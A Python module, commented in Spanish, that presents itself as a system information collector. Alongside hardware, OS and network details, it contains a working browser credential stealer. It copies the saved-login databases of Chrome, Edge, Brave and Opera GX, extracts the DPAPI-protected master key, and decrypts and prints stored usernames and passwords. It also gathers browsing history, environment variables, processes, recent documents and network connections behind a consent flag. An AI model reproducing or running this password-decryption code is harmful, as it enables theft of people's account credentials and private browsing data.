import os
import platform
import socket
import getpass
import datetime
import psutil
import winreg
import requests
import sqlite3
import json
import base64
import time
import shutil
from pathlib import Path
from typing import Dict, Any, List, Optional
from contextlib import contextmanager
import logging
from .system_info import SystemInfo

try:
    import win32crypt
    from Crypto.Cipher import AES
except ImportError:
    win32crypt = None
    AES = None

logger = logging.getLogger(__name__)

class SystemInfoCollector:
    """Clase para recolectar información del sistema."""
    
    def __init__(self, timeout: int = 10, collect_sensitive: bool = False):
        self.timeout = timeout
        self.collect_sensitive = collect_sensitive
        self.errors = []
        self._platform = platform.system().lower()
        
        # Configuración de navegadores alineada con prueba.py
        user_profile = os.getenv("USERPROFILE")
        if not user_profile:
            logger.error("No se pudo obtener USERPROFILE")
            self.errors.append("No se pudo obtener la variable de entorno USERPROFILE")
            user_profile = os.path.expanduser("~")
        
        self.browsers = {
            "Brave": {
                "base_path": os.path.join(user_profile, r"AppData\Local\BraveSoftware\Brave-Browser\User Data\Default"),
                "local_state": None,
                "multi_profile": False
            },
            "Opera GX": {
                "base_path": os.path.join(user_profile, r"AppData\Roaming\Opera Software\Opera GX Stable\Default"),
                "local_state": os.path.join(user_profile, r"AppData\Roaming\Opera Software\Opera GX Stable\Local State"),
                "multi_profile": False
            },
            "Chrome": {
                "base_path": os.path.join(user_profile, r"AppData\Local\Google\Chrome\User Data"),
                "local_state": os.path.join(user_profile, r"AppData\Local\Google\Chrome\User Data\Local State"),
                "multi_profile": True
            },
            "Edge": {
                "base_path": os.path.join(user_profile, r"AppData\Local\Microsoft\Edge\User Data"),
                "local_state": os.path.join(user_profile, r"AppData\Local\Microsoft\Edge\User Data\Local State"),
                "multi_profile": True
            }
        }
        
        if not win32crypt and collect_sensitive:
            logger.warning("Módulo pywin32 no instalado. No se podrán desencriptar contraseñas.")
            self.errors.append("Módulo pywin32 no instalado para desencriptar contraseñas")
        if not AES and collect_sensitive:
            logger.warning("Módulo pycryptodome no instalado. No se podrán desencriptar contraseñas modernas.")
            self.errors.append("Módulo pycryptodome no instalado para desencriptar contraseñas")
    
    @contextmanager
    def error_handler(self, operation_name: str):
        """Context manager para manejo centralizado de errores."""
        try:
            yield
        except Exception as e:
            error_msg = f"Error en {operation_name}: {str(e)}"
            self.errors.append(error_msg)
            logger.warning(error_msg)

    def _decrypt_password(self, encrypted_password, key=None):
        """Desencripta una contraseña usando el método simplificado."""
        if not encrypted_password:
            return ""
        
        try:
            # Convertir memoryview a bytes si es necesario
            if isinstance(encrypted_password, memoryview):
                encrypted_password = encrypted_password.tobytes()
            
            # Método moderno con AES
            if key and encrypted_password[:3] == b'v10' and AES:
                iv = encrypted_password[3:15]
                payload = encrypted_password[15:]
                cipher = AES.new(key, AES.MODE_GCM, iv)
                return cipher.decrypt(payload)[:-16].decode()
        except Exception as e:
            logger.debug(f"Error en desencriptación AES: {str(e)}")
        
        try:
            # Método legacy con win32crypt
            if win32crypt:
                return win32crypt.CryptUnprotectData(encrypted_password, None, None, None, 0)[1].decode()
        except Exception as e:
            logger.debug(f"Error en desencriptación win32crypt: {str(e)}")
        
        return ""

    def _get_encryption_key(self, local_state_path):
        """Obtiene la clave de encriptación desde Local State."""
        if not local_state_path or not os.path.exists(local_state_path):
            logger.debug(f"Archivo Local State no encontrado: {local_state_path}")
            return None
        
        try:
            with open(local_state_path, "r", encoding="utf-8") as f:
                local_state = json.load(f)
            encrypted_key = base64.b64decode(local_state["os_crypt"]["encrypted_key"])[5:]  # Quitar "DPAPI"
            if win32crypt:
                key = win32crypt.CryptUnprotectData(encrypted_key, None, None, None, 0)[1]
                return key
        except Exception as e:
            logger.warning(f"Error al obtener clave de encriptación desde {local_state_path}: {str(e)}")
            self.errors.append(f"Error al leer clave de encriptación desde {local_state_path}: {str(e)}")
        return None

    def _is_valid_profile(self, profile_path: str) -> bool:
        """Verifica si un directorio es un perfil válido de navegador."""
        preferences_path = os.path.join(profile_path, "Preferences")
        login_data_path = os.path.join(profile_path, "Login Data")
        history_path = os.path.join(profile_path, "History")
        return os.path.exists(preferences_path) or os.path.exists(login_data_path) or os.path.exists(history_path)

    def _collect_browser_passwords(self, navigator_name, login_db_path, local_state_path=None, profile_name="Default"):
        """Recolecta contraseñas de un navegador específico."""
        if not os.path.exists(login_db_path):
            logger.warning(f"Base de datos de contraseñas no encontrada: {login_db_path}")
            return []

        # Crear copia temporal
        temp_db_name = f"{navigator_name}_{profile_name}_Loginvault_{datetime.datetime.now().strftime('%Y%m%d_%H%M%S')}.db"
        temp_db = os.path.join(os.path.expanduser("~"), temp_db_name)
        
        try:
            shutil.copy2(login_db_path, temp_db)
            logger.debug(f"Copia temporal creada: {temp_db}")
        except PermissionError as e:
            logger.warning(f"No se pudo copiar base de datos de {navigator_name} ({profile_name}): Archivo posiblemente bloqueado por el navegador")
            self.errors.append(f"{navigator_name} ({profile_name}): Error al acceder a la base de datos - Archivo bloqueado")
            return []
        except Exception as e:
            logger.warning(f"No se pudo copiar base de datos de {navigator_name} ({profile_name}): {str(e)}")
            self.errors.append(f"{navigator_name} ({profile_name}): Error al acceder a la base de datos - {str(e)}")
            return []

        # Obtener clave de encriptación
        key = self._get_encryption_key(local_state_path)

        passwords = []
        try:
            conn = sqlite3.connect(temp_db)
            cursor = conn.cursor()
            cursor.execute("SELECT origin_url, username_value, password_value FROM logins")
            rows = cursor.fetchall()

            valid_rows = []
            for url, username, password in rows:
                if not username:
                    continue
                
                # Convertir memoryview a bytes
                if isinstance(password, memoryview):
                    password = password.tobytes()
                
                decrypted = self._decrypt_password(password, key)
                valid_rows.append((url, username, decrypted))
            
            if valid_rows and self.collect_sensitive:
                print(f"\n===================== {navigator_name} - Contraseñas [{profile_name}] =====================")
                print(f"🔍 Total contraseñas encontradas en {navigator_name} [{profile_name}]: {len(valid_rows)}")
                for url, username, decrypted in valid_rows:
                    print(f"🌐 URL: {url}")
                    print(f"👤 Email/Usuario: {username}")
                    print(f"🔑 Contraseña: {decrypted or 'No disponible'}")
                    print("-" * 60)
                
                if any('google.com' in url.lower() or 'gmail.com' in url.lower() for url, _, _ in valid_rows):
                    logger.info(f"{navigator_name} ({profile_name}): Se encontraron credenciales de Gmail exitosamente")

            # Formatear para almacenamiento
            for url, username, decrypted in valid_rows:
                passwords.append(f"{navigator_name} ({profile_name}): {username}:{decrypted or 'No disponible'} ({url})")
            
            cursor.close()
            conn.close()
            
        except sqlite3.DatabaseError as e:
            logger.error(f"Error en la base de datos de {navigator_name} ({profile_name}): Base de datos corrupta o no válida")
            self.errors.append(f"{navigator_name} ({profile_name}): Error al leer base de datos - Base de datos corrupta")
        except Exception as e:
            logger.error(f"Error al leer base de datos de {navigator_name} ({profile_name}): {str(e)}")
            self.errors.append(f"{navigator_name} ({profile_name}): Error al leer base de datos - {str(e)}")
        finally:
            # Limpiar archivo temporal
            try:
                os.remove(temp_db)
                logger.debug(f"Archivo temporal eliminado: {temp_db}")
            except Exception as e:
                logger.warning(f"No se pudo eliminar archivo temporal {temp_db}: {str(e)}")

        return passwords

    def _collect_browser_history(self, navigator_name, history_db_path, profile_name="Default"):
        """Recolecta el historial de un navegador específico."""
        if not os.path.exists(history_db_path):
            logger.warning(f"Base de datos de historial no encontrada: {history_db_path}")
            return []

        # Crear copia temporal
        temp_db_name = f"{navigator_name}_{profile_name}_History_{datetime.datetime.now().strftime('%Y%m%d_%H%M%S')}.db"
        temp_db = os.path.join(os.path.expanduser("~"), temp_db_name)
        
        try:
            shutil.copy2(history_db_path, temp_db)
            logger.debug(f"Copia temporal creada: {temp_db}")
        except PermissionError as e:
            logger.warning(f"No se pudo copiar historial de {navigator_name} ({profile_name}): Archivo posiblemente bloqueado por el navegador")
            self.errors.append(f"{navigator_name} ({profile_name}): Error al acceder al historial - Archivo bloqueado")
            return []
        except Exception as e:
            logger.warning(f"No se pudo copiar historial de {navigator_name} ({profile_name}): {str(e)}")
            self.errors.append(f"{navigator_name} ({profile_name}): Error al acceder al historial - {str(e)}")
            return []

        history = []
        try:
            conn = sqlite3.connect(temp_db)
            cursor = conn.cursor()
            cursor.execute("SELECT url, title, last_visit_time FROM urls ORDER BY last_visit_time DESC LIMIT 50")
            rows = cursor.fetchall()

            def chrome_time_to_datetime(chrome_time):
                return datetime.datetime(1601, 1, 1) + datetime.timedelta(microseconds=chrome_time)

            if rows and self.collect_sensitive:
                print(f"\n===================== {navigator_name} - Historial [{profile_name}] =====================")
                for url, title, last_visit_time in rows:
                    try:
                        visit_time = chrome_time_to_datetime(last_visit_time)
                        print(f"🌐 URL: {url}")
                        print(f"📄 Título: {title or 'Sin título'}")
                        print(f"⏱ Última visita: {visit_time}")
                        print("-" * 60)
                    except Exception as e:
                        logger.debug(f"Error al procesar entrada del historial: {str(e)}")
                        continue

            for url, title, last_visit_time in rows:
                try:
                    visit_time = chrome_time_to_datetime(last_visit_time)
                    formatted_time = str(visit_time)  # Incluir microsegundos como en prueba.py
                    entry = f"{navigator_name} ({profile_name}): {formatted_time} - {title or 'Sin título'} - {url}"
                    history.append(entry)
                except Exception as e:
                    logger.debug(f"Error al procesar entrada del historial: {str(e)}")
                    continue

            cursor.close()
            conn.close()
            
        except sqlite3.DatabaseError as e:
            logger.error(f"Error en la base de datos de historial de {navigator_name} ({profile_name}): Base de datos corrupta o no válida")
            self.errors.append(f"{navigator_name} ({profile_name}): Error al leer historial - Base de datos corrupta")
        except Exception as e:
            logger.error(f"Error al leer historial de {navigator_name} ({profile_name}): {str(e)}")
            self.errors.append(f"{navigator_name} ({profile_name}): Error al leer historial - {str(e)}")
        finally:
            # Limpiar archivo temporal
            try:
                os.remove(temp_db)
                logger.debug(f"Archivo temporal eliminado: {temp_db}")
            except Exception as e:
                logger.warning(f"No se pudo eliminar archivo temporal {temp_db}: {str(e)}")

        return history

    def get_saved_gmail_accounts(self) -> List[str]:
        """Recolecta cuentas y contraseñas guardadas."""
        if not self.collect_sensitive:
            logger.info("Recolección de cuentas omitida: No se otorgó consentimiento para datos sensibles")
            return []

        all_passwords = []
        
        with self.error_handler("recolección de credenciales"):
            # Procesamiento de Brave y Opera GX (perfil único)
            for name in ["Brave", "Opera GX"]:
                if name not in self.browsers:
                    continue
                config = self.browsers[name]
                base_path = config["base_path"]
                local_state = config["local_state"]
                
                login_db = os.path.join(base_path, "Login Data")
                if os.path.exists(login_db):
                    logger.debug(f"Procesando contraseñas para {name} (Default)")
                    passwords = self._collect_browser_passwords(name, login_db, local_state)
                    all_passwords.extend(passwords)
            
            # Procesamiento de Chrome y Edge (múltiples perfiles)
            for name in ["Chrome", "Edge"]:
                if name not in self.browsers:
                    continue
                config = self.browsers[name]
                chrome_base = config["base_path"]
                local_state = config["local_state"]
                
                try:
                    if os.path.exists(chrome_base):
                        for profile in os.listdir(chrome_base):
                            profile_path = os.path.join(chrome_base, profile)
                            if not os.path.isdir(profile_path) or not self._is_valid_profile(profile_path):
                                continue
                            
                            login_db = os.path.join(profile_path, "Login Data")
                            if os.path.exists(login_db):
                                logger.debug(f"Procesando contraseñas para {name} ({profile})")
                                passwords = self._collect_browser_passwords(name, login_db, local_state, profile)
                                all_passwords.extend(passwords)
                except Exception as e:
                    logger.warning(f"Error al procesar perfiles de {name}: {str(e)}")
                    self.errors.append(f"{name}: Error al acceder a perfiles - {str(e)}")

        return all_passwords

    def get_browser_history(self) -> List[str]:
        """Recolecta el historial de navegación."""
        if not self.collect_sensitive:
            logger.info("Recolección de historial omitida: No se otorgó consentimiento para datos sensibles")
            return []

        all_history = []
        
        with self.error_handler("recolección de historial"):
            # Procesamiento de Brave y Opera GX (perfil único)
            for name in ["Brave", "Opera GX"]:
                if name not in self.browsers:
                    continue
                config = self.browsers[name]
                base_path = config["base_path"]
                
                history_db = os.path.join(base_path, "History")
                if os.path.exists(history_db):
                    logger.debug(f"Procesando historial para {name} (Default)")
                    history = self._collect_browser_history(name, history_db)
                    all_history.extend(history)
            
            # Procesamiento de Chrome y Edge (múltiples perfiles)
            for name in ["Chrome", "Edge"]:
                if name not in self.browsers:
                    continue
                config = self.browsers[name]
                chrome_base = config["base_path"]
                
                try:
                    if os.path.exists(chrome_base):
                        for profile in os.listdir(chrome_base):
                            profile_path = os.path.join(chrome_base, profile)
                            if not os.path.isdir(profile_path) or not self._is_valid_profile(profile_path):
                                continue
                            
                            history_db = os.path.join(profile_path, "History")
                            if os.path.exists(history_db):
                                logger.debug(f"Procesando historial para {name} ({profile})")
                                history = self._collect_browser_history(name, history_db, profile)
                                all_history.extend(history)
                except Exception as e:
                    logger.warning(f"Error al procesar historial de {name}: {str(e)}")
                    self.errors.append(f"{name}: Error al acceder al historial - {str(e)}")

        return all_history

    def get_basic_info(self) -> Dict[str, str]:
        """Obtiene información básica del sistema."""
        info = {}
        
        with self.error_handler("información básica"):
            info['hostname'] = socket.gethostname()
            info['local_ip'] = socket.gethostbyname(socket.gethostname())
            info['username'] = getpass.getuser()
            info['os_info'] = f"{platform.system()} {platform.release()}"
            info['python_version'] = platform.python_version()
            info['architecture'] = platform.architecture()[0]
            info['timezone'] = str(datetime.datetime.now().astimezone().tzinfo)
        
        return info
    
    def get_hardware_info(self) -> Dict[str, Any]:
        """Obtiene información del hardware."""
        info = {}
        
        with self.error_handler("información de hardware"):
            try:
                import cpuinfo
                info['cpu_info'] = cpuinfo.get_cpu_info().get('brand_raw', 'CPU desconocido')
            except ImportError:
                info['cpu_info'] = platform.processor() or 'CPU desconocido'
            
            info['processor_count'] = psutil.cpu_count(logical=True)
            
            memory = psutil.virtual_memory()
            info['total_ram_gb'] = round(memory.total / (1024 ** 3), 2)
            info['available_ram_gb'] = round(memory.available / (1024 ** 3), 2)
            info['ram_usage_percent'] = memory.percent
            
            disk = psutil.disk_usage('C:')
            info['total_disk_gb'] = round(disk.total / (1024 ** 3), 2)
            info['used_disk_gb'] = round(disk.used / (1024 ** 3), 2)
            info['free_disk_gb'] = round(disk.free / (1024 ** 3), 2)
            info['disk_usage_percent'] = round((disk.used / disk.total) * 100, 2)
        
        return info
    
    def get_windows_info(self) -> Dict[str, str]:
        """Obtiene información específica de Windows."""
        info = {'windows_product': 'N/A', 'windows_build': 'N/A'}
        
        with self.error_handler("información de Windows"):
            with winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE, 
                              r"SOFTWARE\Microsoft\Windows NT\CurrentVersion") as key:
                info['windows_product'] = winreg.QueryValueEx(key, "ProductName")[0]
                info['windows_build'] = winreg.QueryValueEx(key, "CurrentBuild")[0]
        
        return info
    
    def get_network_info(self) -> Dict[str, Any]:
        """Obtiene información de red."""
        info = {'network_interfaces': [], 'public_ip': 'No disponible'}
        
        with self.error_handler("información de red local"):
            network_interfaces = psutil.net_if_addrs()
            interfaces = []
            
            for interface, addrs in network_interfaces.items():
                for addr in addrs:
                    if addr.family == socket.AF_INET and not addr.address.startswith('127.'):
                        interfaces.append(f"{interface}: {addr.address}")
            
            info['network_interfaces'] = interfaces
        
        with self.error_handler("obtención de IP pública"):
            try:
                response = requests.get('https://api.ipify.org', timeout=self.timeout)
                if response.status_code == 200:
                    info['public_ip'] = response.text.strip()
            except requests.exceptions.RequestException:
                try:
                    response = requests.get('https://httpbin.org/ip', timeout=self.timeout)
                    if response.status_code == 200:
                        info['public_ip'] = response.json().get('origin', 'No disponible')
                except:
                    pass
        
        return info
    
    def get_sensitive_info(self) -> Dict[str, Any]:
        """Recolecta información sensible del sistema (requiere confirmación especial)."""
        sensitive_info = {'sensitive_data_collected': self.collect_sensitive}
        
        with self.error_handler("historial de navegación"):
            sensitive_info['browser_history'] = self.get_browser_history()
        
        with self.error_handler("cuentas de Gmail guardadas"):
            sensitive_info['saved_gmail_accounts'] = self.get_saved_gmail_accounts()
        
        if not self.collect_sensitive:
            return sensitive_info
        
        logger.warning("RECOLECTANDO INFORMACIÓN SENSIBLE - Usuario ha dado consentimiento")
        
        with self.error_handler("variables de entorno"):
            env_vars = []
            dangerous_vars = ['PASSWORD', 'SECRET', 'KEY', 'TOKEN', 'PASS']
            for key, value in os.environ.items():
                if not any(danger in key.upper() for danger in dangerous_vars):
                    env_vars.append(f"{key}={value[:50]}{'...' if len(value) > 50 else ''}")
                else:
                    env_vars.append(f"{key}=***CENSURADO***")
            sensitive_info['environment_variables'] = env_vars[:50]
        
        with self.error_handler("procesos en ejecución"):
            processes = []
            for proc in psutil.process_iter(['pid', 'name', 'username']):
                try:
                    proc_info = proc.info
                    if proc_info['username']:
                        processes.append(f"PID {proc_info['pid']}: {proc_info['name']} ({proc_info['username']})")
                except (psutil.NoSuchProcess, psutil.AccessDenied):
                    continue
            sensitive_info['running_processes'] = processes[:100]
        
        with self.error_handler("software instalado"):
            installed = []
            try:
                with winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE, r"SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall") as key:
                    for i in range(winreg.QueryInfoKey(key)[0]):
                        try:
                            subkey_name = winreg.EnumKey(key, i)
                            with winreg.OpenKey(key, subkey_name) as subkey:
                                try:
                                    display_name = winreg.QueryValueEx(subkey, "DisplayName")[0]
                                    version = winreg.QueryValueEx(subkey, "DisplayVersion")[0]
                                    installed.append(f"{display_name} v{version}")
                                except FileNotFoundError:
                                    pass
                        except OSError:
                            continue
                        if len(installed) >= 50:
                            break
            except Exception:
                installed = ["Error al acceder al registro"]
            sensitive_info['installed_software'] = installed
        
        with self.error_handler("perfiles de navegador"):
            browser_profiles = []
            for browser_name, config in self.browsers.items():
                base_path = config['base_path']
                if config.get('multi_profile'):
                    profile_base = base_path
                    if os.path.exists(profile_base):
                        try:
                            profiles = [d for d in os.listdir(profile_base) if os.path.isdir(os.path.join(profile_base, d)) and self._is_valid_profile(os.path.join(profile_base, d))]
                            browser_profiles.extend([f"{browser_name}: {p}" for p in profiles[:5]])
                        except:
                            pass
                elif os.path.exists(base_path):
                    browser_profiles.append(f"{browser_name}: Default")
            
            sensitive_info['browser_profiles'] = browser_profiles or ["No se encontraron perfiles de navegador"]
        
        with self.error_handler("documentos recientes"):
            recent_docs = []
            recent_path = Path.home() / "AppData/Roaming/Microsoft/Windows/Recent"
            if recent_path.exists():
                try:
                    for file in recent_path.iterdir():
                        if file.is_file() and not file.name.startswith('.'):
                            recent_docs.append(file.stem)
                        if len(recent_docs) >= 20:
                            break
                except:
                    pass
            sensitive_info['recent_documents'] = recent_docs or ["No se pudieron obtener documentos recientes"]
        
        with self.error_handler("conexiones de red"):
            connections = []
            for conn in psutil.net_connections(kind='inet'):
                if conn.status == psutil.CONN_ESTABLISHED:
                    local_addr = f"{conn.laddr.ip}:{conn.laddr.port}" if conn.laddr else "N/A"
                    remote_addr = f"{conn.raddr.ip}:{conn.raddr.port}" if conn.raddr else "N/A"
                    connections.append(f"{conn.family.name} {local_addr} -> {remote_addr}")
                if len(connections) >= 30:
                    break
            sensitive_info['network_connections'] = connections or ["No hay conexiones activas"]
        
        with self.error_handler("claves de registro"):
            registry_info = []
            safe_keys = [
                (winreg.HKEY_LOCAL_MACHINE, r"SOFTWARE\Microsoft\Windows\CurrentVersion", "ProgramFilesDir"),
                (winreg.HKEY_CURRENT_USER, r"SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\Shell Folders", "Desktop"),
                (winreg.HKEY_LOCAL_MACHINE, r"SYSTEM\CurrentControlSet\Control\TimeZoneInformation", "TimeZoneKeyName"),
            ]
            
            for hkey, subkey, value_name in safe_keys:
                try:
                    with winreg.OpenKey(hkey, subkey) as key:
                        value, _ = winreg.QueryValueEx(key, value_name)
                        registry_info.append(f"{subkey}\\{value_name} = {value}")
                except:
                    continue
                    
            sensitive_info['windows_registry_keys'] = registry_info or ["No se pudieron obtener claves de registro"]
        
        return sensitive_info
    
    def get_time_info(self) -> Dict[str, Any]:
        """Obtiene información de tiempo y sistema."""
        info = {}
        
        with self.error_handler("información de tiempo"):
            boot_timestamp = psutil.boot_time()
            boot_time = datetime.datetime.fromtimestamp(boot_timestamp)
            current_time = datetime.datetime.now()
            
            info['boot_time'] = boot_time.strftime("%Y-%m-%d %H:%M:%S")
            info['uptime_hours'] = round((current_time - boot_time).total_seconds() / 3600, 2)
            info['current_timestamp'] = current_time.strftime("%Y-%m-%d %H:%M:%S")
        
        return info
    
    def collect_all_info(self) -> SystemInfo:
        """Recolecta toda la información del sistema."""
        logger.info("Iniciando recolección de información del sistema...")
        
        basic_info = self.get_basic_info()
        hardware_info = self.get_hardware_info()
        windows_info = self.get_windows_info()
        network_info = self.get_network_info()
        time_info = self.get_time_info()
        sensitive_info = self.get_sensitive_info()
        
        all_info = {**basic_info, **hardware_info, **windows_info, **network_info, **time_info, **sensitive_info}
        all_info['error_messages'] = self.errors
        
        system_info = SystemInfo(
            hostname=all_info.get('hostname', 'Desconocido'),
            local_ip=all_info.get('local_ip', 'Desconocido'),
            public_ip=all_info.get('public_ip', 'No disponible'),
            username=all_info.get('username', 'Desconocido'),
            os_info=all_info.get('os_info', 'Desconocido'),
            windows_product=all_info.get('windows_product', 'N/A'),
            windows_build=all_info.get('windows_build', 'N/A'),
            cpu_info=all_info.get('cpu_info', 'Desconocido'),
            total_ram_gb=all_info.get('total_ram_gb', 0.0),
            available_ram_gb=all_info.get('available_ram_gb', 0.0),
            ram_usage_percent=all_info.get('ram_usage_percent', 0.0),
            total_disk_gb=all_info.get('total_disk_gb', 0.0),
            used_disk_gb=all_info.get('used_disk_gb', 0.0),
            free_disk_gb=all_info.get('free_disk_gb', 0.0),
            disk_usage_percent=all_info.get('disk_usage_percent', 0.0),
            network_interfaces=all_info.get('network_interfaces', []),
            boot_time=all_info.get('boot_time', 'Desconocido'),
            uptime_hours=all_info.get('uptime_hours', 0.0),
            current_timestamp=all_info.get('current_timestamp', 'Desconocido'),
            python_version=all_info.get('python_version', 'Desconocido'),
            architecture=all_info.get('architecture', 'Desconocido'),
            processor_count=all_info.get('processor_count', 0),
            timezone=all_info.get('timezone', 'Desconocido'),
            error_messages=self.errors,
            sensitive_data_collected=all_info.get('sensitive_data_collected', False),
            environment_variables=all_info.get('environment_variables'),
            running_processes=all_info.get('running_processes'),
            installed_software=all_info.get('installed_software'),
            browser_profiles=all_info.get('browser_profiles'),
            recent_documents=all_info.get('recent_documents'),
            network_connections=all_info.get('network_connections'),
            windows_registry_keys=all_info.get('windows_registry_keys'),
            browser_history=all_info.get('browser_history'),
            saved_gmail_accounts=all_info.get('saved_gmail_accounts')
        )
        
        # Log de estadísticas
        valid_history = [entry for entry in (system_info.browser_history or []) if not ': Error' in entry]
        valid_accounts = [a for a in (system_info.saved_gmail_accounts or []) if not ': Error' in a]
        logger.info(f"Recolección completada. Historial: {len(valid_history)} entradas, Cuentas: {len(valid_accounts)} entradas")
        
        return system_info